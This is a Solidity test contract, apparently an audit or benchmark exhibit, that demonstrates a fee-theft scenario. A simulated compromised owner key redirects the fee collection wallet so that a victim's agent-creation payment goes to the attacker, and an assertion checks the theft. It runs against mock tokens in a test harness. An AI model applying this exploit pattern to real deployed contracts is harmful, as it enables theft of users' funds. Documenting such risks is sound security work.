// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_432_L00_r1 is ExhibitHarness {
    address attacker;
    address victim;

    function exploit() internal override {
        attacker = vm.addr(0xBEEF);
        victim = vm.addr(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // admin setup: enable payment token and set create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // simulate compromised owner key: ownership now belongs to attacker
        blueprint.transferOwnership(attacker);

        // fund victim and approve protocol for fee payment
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // attacker (compromised owner) redirects fee wallet to itself
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);

        // normal user traffic continues; fee is siphoned to attacker
        bytes32 pid = keccak256Project();
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        assertEq(mockToken.balanceOf(attacker), 100e18, "fee not siphoned to attacker");
    }

    function keccak256Project() private pure returns (bytes32) {
        return keccak256("project-1");
    }
}
